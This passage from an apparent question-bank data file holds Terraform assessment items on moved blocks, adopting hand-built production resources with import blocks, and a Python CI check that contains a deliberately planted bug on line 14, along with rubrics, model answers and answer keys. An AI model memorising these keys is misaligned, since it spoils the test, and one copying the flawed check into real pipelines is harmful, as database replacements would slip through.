      'Terraform identifies objects by their **address** in the state. Moving a resource into a module changes its address, so by default Terraform reads the change as "destroy the object at the old address, create one at the new address". For a database that means deleting production data, as this plan shows: one destroy, one create, same identifier.\n\nA `moved` block (Terraform 1.1 and later) states the refactor explicitly:\n\n```\nmoved {\n  from = aws_db_instance.orders\n  to   = module.orders_db.aws_db_instance.this\n}\n```\n\nTerraform renames the object in the state before planning, so the new plan should show the move and no add or destroy. Read that new plan before approving: any remaining `~` or `-/+` on the database is a real configuration difference to investigate.\n\n`terraform state mv` does the same rename imperatively, outside the reviewed plan, which the team rules forbid. An `import` block adopts an object into an address, but leaves the old address in the state, so the destroy remains, aimed at the same database. `create_before_destroy` and `prevent_destroy` change how a destroy is carried out or refused; they do not turn it into a move.',
    productionImplications:
      'Refactors are the most common way a harmless-looking pull request plans to destroy stateful resources. Make CI fail on any delete of a stateful resource type unless a person explicitly approves it, keep `prevent_destroy` and provider-side deletion protection on databases, and keep historical `moved` blocks in shared modules so callers on older versions still move instead of replacing.',
    misconceptions: [
      {
        claim: 'Renaming a resource or moving it into a module is a code-only change.',
        correction: 'The address is the identity Terraform uses in the state. Without a recorded move, a new address is a new object.',
      },
      {
        claim: 'An import block is the general fix for objects Terraform wants to create.',
        correction: 'Import adopts objects that are not yet in the state. An object already in the state at another address needs a move, not a second claim.',
      },
    ],
    modelAnswer:
      'The plan destroys the database at the old address and creates an empty one at the new address, because Terraform tracks objects by address. The pull request needs a moved block from aws_db_instance.orders to module.orders_db.aws_db_instance.this; Terraform then rebinds the existing object and the plan should show a move with no add or destroy. An import block would be a trap: it adopts the database into the new address but leaves the old address in state, so the destroy stays and deletes the same database. State mv would work but bypasses the reviewed plan.',
    followUps: [
      {
        prompt: 'What would you add to CI so that a plan like the first one cannot be applied by accident?',
        difficulty: 'advanced',
        keyPoints: [
          'Save the plan and render it as JSON with terraform show -json',
          'Fail when a resource of a protected type has "delete" in its actions, which covers deletes and both replacement orders',
          'Require an explicit, recorded human override for intended deletions',
          'Keep prevent_destroy and provider deletion protection as independent layers',
        ],
        modelAnswer:
          'I would save every plan, render it with terraform show -json and run a check over resource_changes that fails when a protected type such as a database or bucket has delete in its action list. That catches plain deletes and both kinds of replacement. An intended deletion then needs an explicit, reviewed override. Prevent_destroy and the provider\'s own deletion protection stay on as separate layers, because each fails in different ways.',
      },
    ],
    prerequisites: ['Terraform state and addresses', 'Terraform modules'],
    versions: [{ tech: 'Terraform', range: '1.1 and later for moved blocks; 1.5 and later for import blocks' }],
    references: [
      { title: 'Terraform documentation: Refactor modules (moved blocks)', url: 'https://developer.hashicorp.com/terraform/language/modules/develop/refactoring', kind: 'official' },
      { title: 'Terraform documentation: Import existing resources', url: 'https://developer.hashicorp.com/terraform/language/import', kind: 'official' },
      { title: 'Terraform tutorial: Import Terraform configuration', url: 'https://developer.hashicorp.com/terraform/tutorials/state/state-import', kind: 'official' },
      { title: 'Terraform documentation: The lifecycle meta-argument', url: 'https://developer.hashicorp.com/terraform/language/meta-arguments/lifecycle', kind: 'official' },
    ],
    estimatedSeconds: 120,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['key', 'distractors', 'explanation', 'references', 'claims'],
      fingerprint: 'f7b081e8ce367582',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-027',
    tags: ['terraform', 'import', 'remote-state', 'sensitive-values', 'environments'],
    difficulty: 'advanced',
    format: 'case-study',
    interaction: 'open',
    title: 'Bringing a hand-built production estate under Terraform',
    prompt:
      'A team runs its production orders platform on AWS: a VPC, an RDS PostgreSQL instance and an S3 bucket, all created by hand in the console two years ago. Staging was later built from Terraform modules, applied from one engineer\'s laptop with local state, and its `staging.tfvars`, committed to the repository, contains the staging database password. Leadership wants production managed by the same modules, applied only by the CI pipeline, without downtime or data loss.\n\nDescribe how you would get there: the order of the work, what you would check at each step, and the safeguards you would put in place.',
    rubric: [
      { id: 'state', text: 'Moves state to a remote backend with locking, encryption at rest, versioning and narrow access, with a separate state per environment applied by the pipeline', weight: 3, level: 'must' },
      { id: 'import', text: 'Adopts each production resource with import blocks into the module addresses and iterates on the configuration until the plan shows only imports, with no replacement of the database or bucket', weight: 3, level: 'must' },
      { id: 'diff-reading', text: 'Reads the import plan critically: any update means the code differs from reality and must be adjusted to match first, and anything forcing replacement is a stop', weight: 2, level: 'must' },
      { id: 'secrets', text: 'Treats the committed password as leaked (rotate it, remove it from the repository), and treats state and plan files as secrets because sensitive values are stored in them', weight: 2, level: 'senior' },
      { id: 'protection', text: 'Protects stateful resources before the first apply: prevent_destroy, provider deletion protection, verified backups and a tested restore', weight: 2, level: 'senior' },
      { id: 'ci', text: 'Puts plan review in CI: plan on the pull request, approved saved plan applied, a JSON policy check on deletes and replacements, and an OIDC role per environment with least privilege', weight: 2, level: 'staff' },
      { id: 'later-refactors', text: 'Plans for later refactors with moved blocks and versioned modules, and keeps environments from sharing credentials (not workspaces with one role)', weight: 1, level: 'staff' },
    ],
    redFlags: [
      'Recreates production from the modules and migrates the data afterwards',
      'Keeps applying from a laptop, or commits the state file to Git',
      'Says sensitive = true makes the state safe',
      'Approves the first import plan without checking for updates or replacements',
      'Uses one set of cloud credentials for staging and production',
    ],
    explanation:
      'The work is mostly about making Terraform\'s picture of production match reality before Terraform is allowed to change anything.\n\n**1. Foundations.** A remote backend with locking (for example S3 with `use_lockfile`; DynamoDB locking is deprecated in the S3 backend), encryption, bucket versioning and access limited to the pipeline\'s role. One state per environment, in separate directories or configurations, applied with separate credentials: the Terraform documentation says workspaces are not appropriate for deployments that need separate credentials and access controls. Move staging\'s local state there too.\n\n**2. Secrets.** The staging password is in Git history: rotate it and remove it from the repository. Know that `sensitive = true` only hides values in CLI output; Terraform stores them in state and in saved plans, so both are secrets. Where the provider supports it, ephemeral values or write-only arguments keep a value out of state, and a secret manager is the source of truth.\n\n**3. Protection before adoption.** Turn on RDS deletion protection and confirm a recent snapshot can be restored. Add `prevent_destroy` to the database and bucket in the module.\n\n**4. Import.** Write `import` blocks (Terraform 1.5 and later) mapping each existing resource ID to its module address, then plan. The goal is a plan that says only "to import". Every proposed update means the code disagrees with reality: change the code to match, not the reality. Anything forcing replacement is a hard stop. Iterate until the plan is clean, then let the pipeline apply it.\n\n**5. Steady state.** Plans run on pull requests and are reviewed; the approved saved plan is applied; a check over `terraform show -json` fails on deletes or replacements of protected types; each environment has its own OIDC-federated role. Future refactors use `moved` blocks.',
    productionImplications:
      'Adoption projects fail when a team trusts the modules more than the running system. Production has two years of manual tweaks (parameter groups, tags, rules added during incidents) that the staging modules do not know about. A clean import plan is the proof that nothing will change. Budget time for small differences, and resist the urge to "fix" them during the import: first adopt as-is, then change through normal reviewed plans.',
    misconceptions: [
      {
        claim: 'Importing a resource changes nothing in the real infrastructure.',
        correction: 'The import itself does not, but the same plan applies the configuration: if the code differs from reality, the apply updates or even replaces the imported resource.',
      },
      {
        claim: 'Marking a variable sensitive keeps the secret out of the state.',
        correction: 'It hides the value from CLI output. Terraform stores sensitive values in state and plan files.',
      },
    ],
    modelAnswer:
      'First the foundations: a remote backend with locking, encryption, versioning and access only for the pipeline, with separate state and separate credentials per environment, and staging\'s local state moved there. The committed password is leaked, so I rotate it and remove it, and from then on I treat state and plans as secrets, because sensitive only hides output. Before Terraform touches production I turn on deletion protection, check that a snapshot restores, and add prevent_destroy. Then I write import blocks for the VPC, the database and the bucket into the module addresses and plan. I iterate on the code until the plan shows only imports: every update means the code is wrong about reality, and any replacement is a stop. The pipeline applies that clean plan. After that, every change is a reviewed plan from CI with a JSON check that blocks deletes and replacements of stateful resources, and refactors use moved blocks.',
    followUps: [
      {
        prompt: 'The import plan for the database shows `~ parameter_group_name = "orders-tuned" -> "default.postgres16"`. What do you do?',
        difficulty: 'advanced',
        keyPoints: [
          'The running database uses a custom parameter group the module does not know about',
          'Applying would switch it back to the default parameters, possibly with a restart and a performance regression',
          'Add the parameter group to the configuration (import it too) so the plan shows no change',
          'Only then apply, and change parameters later through reviewed plans',
        ],
        modelAnswer:
          'That line says production uses a tuned parameter group the module does not declare, and the apply would reset the database to defaults, maybe with a restart and certainly with different tuning. I would not apply it. I add the parameter group to the configuration, import it as well, and point the instance at it, then re-plan until the database shows only the import. Changing the parameters is a separate, later decision.',
      },
    ],
    prerequisites: ['Terraform state, plan and drift', 'Secrets management'],
    versions: [{ tech: 'Terraform', range: '1.5 and later for import blocks; 1.10 and 1.11 for ephemeral values and write-only arguments' }],
    references: [
      { title: 'Terraform tutorial: Import Terraform configuration', url: 'https://developer.hashicorp.com/terraform/tutorials/state/state-import', kind: 'official' },
      { title: 'Terraform documentation: Manage sensitive data', url: 'https://developer.hashicorp.com/terraform/language/manage-sensitive-data', kind: 'official' },
      { title: 'Terraform documentation: S3 backend', url: 'https://developer.hashicorp.com/terraform/language/backend/s3', kind: 'official' },
      { title: 'Terraform documentation: Workspaces', url: 'https://developer.hashicorp.com/terraform/language/state/workspaces', kind: 'official' },
      { title: 'Terraform tutorial: Running Terraform in automation', url: 'https://developer.hashicorp.com/terraform/tutorials/automation/automate-terraform', kind: 'official' },
    ],
    estimatedSeconds: 600,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['rubric', 'explanation', 'references', 'claims'],
      fingerprint: '37a79eb1eb925e8d',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-028',
    tags: ['terraform', 'plan-json', 'policy-as-code', 'ci-cd', 'replacement'],
    difficulty: 'advanced',
    format: 'identify-bug',
    interaction: 'line-select',
    title: 'A CI check that lets a database replacement through',
    prompt:
      'The CI pipeline saves every Terraform plan, runs `terraform show -json tfplan > plan.json`, and then runs the check below, constructed for this question. The pipeline blocks the apply when the check exits with a non-zero status. Last week a plan that replaced the production database (`-/+`) passed the check.\n\nSelect the **one line** that must change.',
    snippet: {
      language: 'python',
      code: code`
        import json
        import sys

        PROTECTED_TYPES = {"aws_db_instance", "aws_s3_bucket", "aws_dynamodb_table"}

        def main(path):
            with open(path) as f:
                plan = json.load(f)
            if plan.get("format_version", "").split(".")[0] != "1":
                sys.exit("unsupported plan format")
            blocked = []
            for rc in plan.get("resource_changes", []):
                actions = rc["change"]["actions"]
                if rc["type"] in PROTECTED_TYPES and actions == ["delete"]:
                    blocked.append(f'{rc["address"]}: {"+".join(actions)}')
            for line in blocked:
                print("BLOCKED", line)
            sys.exit(1 if blocked else 0)

        if __name__ == "__main__":
            main(sys.argv[1])
      `,
    },
    answer: [14],
    lineNotes: {
      '9': 'Checking the major format version follows the documented versioning rule: minor versions are backward-compatible additions, a new major version is not backward-compatible.',
      '12': '`resource_changes` is a flat list that includes resources inside modules, with their full addresses, so nested modules are covered.',
      '13': 'The actions array is the right field to read.',
    },
    explanation:
      'In the JSON plan, each entry of `resource_changes` has `change.actions`, one of `["no-op"]`, `["create"]`, `["read"]`, `["update"]`, `["delete", "create"]`, `["create", "delete"]` or `["delete"]`. The two replacement forms record the order (delete first, or create first with `create_before_destroy`). The documentation explains that they are split this way so that a consumer can look for `"delete"` in the array to catch every deletion.\n\nLine 14 compares the whole array with `["delete"]`, so it blocks only plain destroys and lets both replacements through. A replacement of a database is a destroy of the existing database followed by a new, empty one. The condition should be `"delete" in actions`.\n\nOther lines are sound: the format check follows the documented versioning rule, and `resource_changes` already includes resources in nested modules.',
    productionImplications:
      'A policy check is only as good as its test cases. Keep a small set of plan JSON fixtures (a create, an update, a delete, both replacement orders, a moved resource, an import) and run the check against them in its own CI. Report `action_reason` (for example `replace_because_cannot_update`) in the message so reviewers see why a replacement was planned. Keep the check as one layer next to `prevent_destroy` and the provider\'s deletion protection.',
    misconceptions: [
      {
        claim: 'A replacement is an update, so a check for deletions does not need to consider it.',
        correction: 'A replacement destroys the existing object. For a stateful resource it loses the data unless something else preserves it.',
      },
      {
        claim: 'Reading the human-readable plan output with a regular expression is as reliable as reading the JSON.',
        correction: 'The text output is for people and can change between versions; the JSON format is versioned and documented for programs.',
      },
    ],
    modelAnswer:
      'Line 14. It only blocks when the action list is exactly delete, but a replacement shows up as delete then create, or create then delete with create_before_destroy, so the database replacement passed. The JSON format is designed so you check whether delete is in the list, which catches all three. I would also keep fixtures for each action shape and test the check against them.',
    followUps: [
      {
        prompt: 'An engineer genuinely needs to replace a bucket. How should the pipeline let that through without weakening the check?',
        difficulty: 'intermediate',
        keyPoints: [
          'An explicit, reviewed exception that names the resource address and the plan it applies to',
          'Recorded approval by someone other than the author',
          'The exception expires with that plan rather than turning the check off',
          'Evidence that the data is preserved or not needed (backup, copy, migration)',
        ],
        modelAnswer:
          'Through an explicit exception: the pull request names the address it intends to replace, a second person approves it, and the check accepts exactly that address for that plan. The approval records why the data is safe, for example a verified copy. The exception does not outlive the change, so the next accidental replacement is still blocked.',
      },
    ],
    prerequisites: ['Terraform plan', 'JSON', 'Python basics'],
    versions: [{ tech: 'Terraform JSON output format', range: 'format_version 1.x' }],
    references: [
      { title: 'Terraform documentation: JSON output format', url: 'https://developer.hashicorp.com/terraform/internals/json-format', kind: 'official' },
      { title: 'Terraform documentation: terraform plan command', url: 'https://developer.hashicorp.com/terraform/cli/commands/plan', kind: 'official' },
    ],
    estimatedSeconds: 120,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['key', 'explanation', 'references', 'claims'],
      fingerprint: '95cdf65e9163a7e4',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
])
